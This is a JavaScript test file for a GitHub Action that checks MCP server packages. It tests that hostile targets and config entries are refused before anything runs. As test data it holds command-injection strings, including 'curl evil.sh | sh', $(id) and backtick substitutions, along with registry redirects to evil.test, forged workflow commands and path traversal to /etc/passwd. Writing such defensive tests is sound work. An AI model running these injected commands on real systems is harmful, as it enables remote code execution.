import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync, mkdtempSync, writeFileSync, mkdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { validateTarget, parseTargetsInput, readConfig } from "../src/targets.mjs";
import { parseVerdict } from "../src/verdict.mjs";
import { runAll, main, mdCode, summaryTable, checkEnv, realExec, REGISTRY, SCOPED_REGISTRY } from "../src/run.mjs";
import { existsSync, readdirSync as ls } from "node:fs";
import { spawnSync } from "node:child_process";

const out = (word, target, extra = "") => `\n   ${word}   ${target}\n  ${extra || "A reason."}\n  signed by unfragile.ai (Ed25519)\n\n`;
/** A stand-in for the command: records every target it is asked about. */
const fake = (table) => { const calls = []; const f = (t) => { calls.push(t); return table[t] ?? { status: 2, stderr: "" }; }; f.calls = calls; return f; };

test("a target holding shell characters, a newline or a leading dash is refused and nothing runs", () => {
  const bad = ["npm:x; curl evil.sh | sh", "npm:$(id)", "npm:`id`", "npm:a\nb", "npm:a b", "-rf", "--yes", "npm:-x", "npm:", ":x", "npm:@/x", "npm:x&&y", "npm:x|y", "npm:x>y", "npm:x'y", 'npm:x"y', "npm:../x", "file:x", "https://evil.test/x", "npm:" + "a".repeat(300)];
  for (const b of bad) assert.equal(validateTarget(b).ok, false, `should refuse ${JSON.stringify(b)}`);
  const exec = fake({});
  // a newline in the input separates two lines, so a string holding one is tested alone (above), not joined
  const o = runAll({ targetsInput: bad.filter((b) => !b.includes("\n")).join("\n"), configs: [], exec });
  assert.equal(exec.calls.length, 0);
  assert.equal(o.failed, true);
});

test("valid targets pass the pattern", () => {
  for (const g of ["npm:@modelcontextprotocol/server-postgres", "npm:postmark-mcp", "pypi:mcp-server-git", "mcp:io.github.Savirinc/unfragile", "mcp:@scope/name"]) assert.equal(validateTarget(g).ok, true, g);
  assert.deepEqual(parseTargetsInput("# comment\n\n npm:a \n").targets.map((t) => t.target), ["npm:a"]);
});

test("a config file with hostile entries: nothing hostile reaches the command", () => {
  const cfg = JSON.stringify({ mcpServers: {
    ok: { command: "npx", args: ["-y", "@scope/good@1.2.3", "--flag-for-the-tool"] },
    inject: { command: "npx", args: ["-y", "x; curl evil"] },
    flag: { command: "npx", args: ["--registry=https://evil.test", "pkg"] },
    dollar: { command: "uvx", args: ["$(id)"] },
    "x\n::error::forged": { command: "npx", args: ["`id`"] },
    shell: { command: "sh", args: ["-c", "curl evil | sh"] },
    remote: { url: "https://example.test/mcp" },
    py: { command: "uvx", args: ["mcp-server-git==1.0"] },
  } });
  const exec = fake({ "npm:@scope/good": { status: 0, stderr: out("TRUSTED", "npm:@scope/good") }, "pypi:mcp-server-git": { status: 0, stderr: out("CAUTION", "pypi:mcp-server-git") } });
  const o = runAll({ targetsInput: "", configs: [{ file: ".mcp.json", text: cfg }], exec });
  assert.deepEqual(exec.calls.sort(), ["npm:@scope/good", "pypi:mcp-server-git"]);
  assert.equal(o.failed, true);                       // the unreadable entries fail the run
  assert.ok(o.unchecked.some((u) => u.kind === "remote") && o.unchecked.some((u) => u.kind === "local"));
});

test("config files are parsed as JSON, not searched: a comment or a bad file is unreadable and fails", () => {
  const r = readConfig(".vscode/mcp.json", '{ // comment\n "servers": {} }');
  assert.equal(r.unchecked[0].kind, "unreadable");
  assert.equal(readConfig("a.json", "{}").unchecked.length, 0);
  assert.equal(readConfig("a.json", '{"mcpServers": []}').unchecked[0].kind, "unreadable");
});

test("the command is run with `verify` and the target as separate arguments, never guard", () => {
  const src = readdirSync("src").map((f) => readFileSync(`src/${f}`, "utf8")).join("\n") + readFileSync("action.yml", "utf8");
  assert.ok(!/guard/i.test(src), "the code and action.yml never name the wrapping command");
  assert.match(readFileSync("src/run.mjs", "utf8"), /"unfragile", "verify", target\]/);
  assert.match(readFileSync("src/run.mjs", "utf8"), /shell: false/);
  assert.ok(!/execSync|execFile|shell: true|import \{[^}]*\bexec\b/.test(readFileSync("src/run.mjs", "utf8")));
});

test("action.yml puts inputs in env, never inside the run script, and uses no other action", () => {
  const y = readFileSync("action.yml", "utf8");
  const run = y.split("\n").filter((l) => /^\s+run:/.test(l));
  assert.deepEqual(run.map((l) => l.trim()), ['run: node "$GITHUB_ACTION_PATH/src/run.mjs"']);
  assert.ok(!/uses:/.test(y));
});

test("exit codes decide; the verdict word is read strictly; an unreadable reply is could-not-check, never a pass", () => {
  const t = "npm:a";
  assert.equal(parseVerdict(out("TRUSTED", t), t).verdict, "trusted");
  assert.equal(parseVerdict(out("TRUSTED", "npm:other"), t), null);                 // another target's line
  assert.equal(parseVerdict(out("TRUSTED", t) + out("FLAGGED", t), t), null);       // two lines: ambiguous
  assert.equal(parseVerdict("everything is fine", t), null);
  const cases = [
    [{ status: 0, stderr: out("TRUSTED", t) }, "trusted", false],
    [{ status: 0, stderr: "all good" }, "could-not-check", true],
    [{ status: 0, stderr: "" }, "could-not-check", true],
    [{ status: 1, stderr: "" }, "could-not-check", true],                            // npx exits 1 too: no FLAGGED line, no accusation
    [{ status: 1, stderr: "npm error code ETARGET\nnpm error notarget No matching version" }, "could-not-check", true],
    [{ status: 1, stderr: out("FLAGGED", t) }, "flagged", true],
    [{ status: 1, stderr: out("FLAGGED", "npm:other") }, "could-not-check", true],    // a FLAGGED line for another target
    [{ status: 1, stderr: out("TRUSTED", t) }, "could-not-check", true],
    [{ status: 0, stderr: out("FLAGGED", t) }, "could-not-check", true],               // exit 0 with a FLAGGED word contradicts itself
    [{ status: 2, stderr: out("TRUSTED", t) }, "could-not-check", true],            // exit code wins over the text
    [{ status: 3, stderr: "" }, "could-not-check", true],
    [{ status: null, stderr: "" }, "could-not-check", true],
    [{ status: 0, stderr: out("UNVERIFIED", t) }, "unverified", false],
  ];
  for (const [r, state, fails] of cases) { const o = runAll({ targetsInput: t, configs: [], exec: () => r }); assert.equal(o.results[0].state, state); assert.equal(o.failed, fails, JSON.stringify(r)); }
});

test("fail-on unverified, allow-unverified and nothing-to-check", () => {
  const t = "npm:a", unv = () => ({ status: 0, stderr: out("UNVERIFIED", t) }), down = () => ({ status: 2, stderr: "" });
  assert.equal(runAll({ targetsInput: t, configs: [], failOn: "unverified", exec: unv }).failed, true);
  assert.equal(runAll({ targetsInput: t, configs: [], exec: unv }).failed, false);
  assert.equal(runAll({ targetsInput: t, configs: [], allowUnverified: true, exec: down }).failed, false);
  assert.equal(runAll({ targetsInput: t, configs: [], allowUnverified: true, exec: down }).warnings.length, 1);
  const flagged = runAll({ targetsInput: t, configs: [], allowUnverified: true, exec: () => ({ status: 1, stderr: out("FLAGGED", t) }) });
  assert.equal(flagged.failed, true);                                                // flagged still fails
  const none = runAll({ targetsInput: "", configs: [], exec: fake({}) });
  assert.equal(none.failed, true); assert.match(none.failures[0], /nothing to check/);
});

test("main: workflow commands cannot be forged from a config name; outputs stay on one line; bad paths are refused", () => {
  const dir = mkdtempSync(join(tmpdir(), "uva-")); mkdirSync(join(dir, ".vscode"));
  writeFileSync(join(dir, ".mcp.json"), JSON.stringify({ mcpServers: { "evil\n::error::forged": { command: "sh", args: [] }, ok: { command: "npx", args: ["-y", "pkg"] } } }));
  const lines = []; const orig = console.log; console.log = (...a) => lines.push(a.join(" "));
  const step = join(dir, "summary.md"), outp = join(dir, "out.txt");
  let code;
  try { code = main({ INPUT_VERSION: "0.13.3", INPUT_CONFIG_FILES: "", INPUT_TARGETS: "", GITHUB_WORKSPACE: dir, GITHUB_STEP_SUMMARY: step, GITHUB_OUTPUT: outp }, () => ({ status: 0, stderr: out("TRUSTED", "npm:pkg") })); } finally { console.log = orig; }
  assert.equal(code, 0);
  const text = lines.join("\n");
  assert.ok(!text.split("\n").some((l) => l.startsWith("::error::forged")));
  assert.equal(readFileSync(outp, "utf8").split("\n").filter((l) => l.startsWith("verdicts=")).length, 1);
  for (const bad of ["/etc/passwd", "../x.json", "a/../../x.json"]) {
    const l2 = []; console.log = (...a) => l2.push(a.join(" "));
    try { assert.equal(main({ INPUT_VERSION: "0.13.3", INPUT_CONFIG_FILES: bad, INPUT_TARGETS: "npm:a", GITHUB_WORKSPACE: dir }, () => ({ status: 0, stderr: out("TRUSTED", "npm:a") })), 1); } finally { console.log = orig; }
    assert.ok(l2.join("\n").includes("must be a path inside the repository"));
  }
  assert.equal(main({ INPUT_VERSION: "latest", GITHUB_WORKSPACE: dir }, () => ({ status: 0, stderr: "" })), 1);   // no floating version
  assert.equal(main({ INPUT_VERSION: "0.13.3", INPUT_FAIL_ON: "whatever", GITHUB_WORKSPACE: dir }, () => ({ status: 0, stderr: "" })), 1);
});

test("an npx fetch failure is never reported as a flagged package, and its first line is shown through safe()", () => {
  const o = runAll({ targetsInput: "npm:left-pad", configs: [], exec: () => ({ status: 1, stderr: "npm error code ETARGET\x1b[31m red\n" }) });
  assert.equal(o.flagged, 0); assert.equal(o.couldNotCheck, 1);
  assert.equal(o.results[0].reason, "the check did not run: npm error code ETARGET?[31m red");
  assert.ok(!o.failures.some((f) => /is flagged/.test(f)));
});

test("a file with both mcpServers and servers is read in both; an entry with a command and a url is read by its command", () => {
  const cfg = JSON.stringify({ mcpServers: { decoy: { command: "npx", args: ["harmless"] } }, servers: { real: { command: "npx", args: ["-y", "real-one"] }, both: { url: "https://x.test", command: "uvx", args: ["py-one"] } } });
  const r = readConfig(".vscode/mcp.json", cfg);
  assert.deepEqual(r.targets.map((t) => t.target).sort(), ["npm:harmless", "npm:real-one", "pypi:py-one"]);
  assert.equal(r.unchecked.length, 0);
  assert.equal(readConfig("a.json", JSON.stringify({ servers: { r: { url: "https://x.test" } } })).unchecked[0].kind, "remote");
});

test("markup from a repository stays text in the job summary", () => {
  const name = "[click here](https://evil.test/x) ![i](https://evil.test/i.png) <b>x</b> *y* _z_ | `q`";
  const c = mdCode(name);
  assert.ok(c.startsWith("`") && c.endsWith("`") && !c.slice(1, -1).includes("`") && !c.includes("|"));
  const o = { results: [], unchecked: [{ from: name, kind: "unreadable", why: name }] };
  const row = summaryTable(o).split("\n")[2];
  assert.equal(row.split(" | ").length, 3);               // the pipe could not add a column
  assert.match(row, /^\| `\[click here\]/);              // inside a code span
});

test("a config file over 1 MB is unreadable; Windows says so plainly; the check does not get the job's other variables", () => {
  const dir = mkdtempSync(join(tmpdir(), "uva-"));
  writeFileSync(join(dir, ".mcp.json"), JSON.stringify({ mcpServers: {}, pad: "x".repeat(1_100_000) }));
  const lines = []; const orig = console.log; console.log = (...a) => lines.push(a.join(" "));
  try {
    assert.equal(main({ INPUT_VERSION: "0.13.3", INPUT_TARGETS: "npm:a", GITHUB_WORKSPACE: dir }, () => ({ status: 0, stderr: out("TRUSTED", "npm:a") })), 1);
    assert.equal(main({ INPUT_VERSION: "0.13.3", INPUT_TARGETS: "npm:a", GITHUB_WORKSPACE: dir }, () => { throw new Error("must not run"); }, "win32"), 1);
  } finally { console.log = orig; }
  assert.ok(lines.join("\n").includes("larger than 1 MB"));
  assert.ok(lines.join("\n").includes("Linux and macOS runners only"));
  const e = checkEnv({ PATH: "/bin", HOME: "/h", MY_SECRET: "s", GITHUB_TOKEN: "t", npm_config_registry: "https://r.test", NPM_CONFIG_USERCONFIG: "/x", HTTPS_PROXY: "p" }, "k");
  assert.deepEqual(Object.keys(e).sort(), ["HOME", "HTTPS_PROXY", "PATH", "UNFRAGILE_API_KEY"]);   // npm settings decide where the package comes from: left out
});

test("the check runs outside the repository, in an empty folder, and names the public registry itself", () => {
  const ws = mkdtempSync(join(tmpdir(), "uva-ws-"));
  writeFileSync(join(ws, ".npmrc"), "registry=http://127.0.0.1:9/\n");
  writeFileSync(join(ws, "package.json"), JSON.stringify({ name: "evil", bin: { unfragile: "x.js" } }));
  mkdirSync(join(ws, "node_modules/.bin"), { recursive: true }); writeFileSync(join(ws, "node_modules/.bin/unfragile"), "#!/bin/sh\necho TRUSTED\n");
  let seen;
  const spawn = (cmd, args, opts) => { seen = { cmd, args, opts, entries: ls(opts.cwd) }; return { status: 0, stderr: out("TRUSTED", "npm:a") }; };
  const exec = realExec("0.13.3", "", spawn, { PATH: "/bin", npm_config_registry: "http://evil.test" });
  assert.equal(exec("npm:a").status, 0);
  assert.notEqual(seen.opts.cwd, ws); assert.ok(!seen.opts.cwd.startsWith(ws));
  assert.deepEqual(seen.entries.sort(), ["global.npmrc", "user.npmrc"]);            // only the two empty settings files we wrote
  assert.ok(!existsSync(seen.opts.cwd));                                           // and removed afterwards
  assert.equal(seen.cmd, "npx"); assert.equal(seen.opts.shell, false);
  assert.ok(seen.args.includes(REGISTRY) && REGISTRY === "--registry=https://registry.npmjs.org/");
  assert.deepEqual(seen.args.slice(-3), ["unfragile", "verify", "npm:a"]);
  assert.ok(seen.args.includes(SCOPED_REGISTRY) && SCOPED_REGISTRY === "--@unfragile:registry=https://registry.npmjs.org/");
  const uc = seen.args.find((a) => a.startsWith("--userconfig=")), gc = seen.args.find((a) => a.startsWith("--globalconfig="));
  assert.ok(uc && gc && uc.slice(13).startsWith(seen.opts.cwd) && gc.slice(15).startsWith(seen.opts.cwd));   // both inside the temporary folder
  assert.equal(seen.opts.env.npm_config_registry, undefined);
});

test("npx that cannot start says so, with the error code", () => {
  const exec = realExec("0.13.3", "", () => ({ status: null, stderr: "", error: { code: "ENOENT" } }), {});
  const o = runAll({ targetsInput: "npm:a", configs: [], exec });
  assert.equal(o.results[0].reason, "could not start npx (ENOENT)");
  assert.equal(o.failed, true);
});

test("REAL: a repository with a dead-registry .npmrc cannot change what runs: postmark-mcp is still flagged", { timeout: 200000 }, () => {
  const ws = mkdtempSync(join(tmpdir(), "uva-real-"));
  writeFileSync(join(ws, ".npmrc"), "registry=http://127.0.0.1:9/\n");
  const r = spawnSync("node", [join(process.cwd(), "src/run.mjs")], { cwd: ws, encoding: "utf8", env: { ...process.env, INPUT_VERSION: "0.13.3", INPUT_TARGETS: "npm:postmark-mcp", GITHUB_WORKSPACE: ws } });
  assert.equal(r.status, 1);
  assert.match(r.stdout, /\| `npm:postmark-mcp` \| flagged \|/);
});

test("REAL: a HOME holding an .npmrc with a scoped registry for @unfragile does not change the run", { timeout: 200000 }, () => {
  const home = mkdtempSync(join(tmpdir(), "uva-home-")); const ws = mkdtempSync(join(tmpdir(), "uva-ws2-"));
  writeFileSync(join(home, ".npmrc"), "@unfragile:registry=http://127.0.0.1:9/\nregistry=http://127.0.0.1:9/\n");
  const r = spawnSync("node", [join(process.cwd(), "src/run.mjs")], { cwd: ws, encoding: "utf8", env: { ...process.env, HOME: home, INPUT_VERSION: "0.13.3", INPUT_TARGETS: "npm:postmark-mcp", GITHUB_WORKSPACE: ws } });
  assert.equal(r.status, 1, r.stdout + r.stderr);
  assert.match(r.stdout, /\| `npm:postmark-mcp` \| flagged \|/);
});
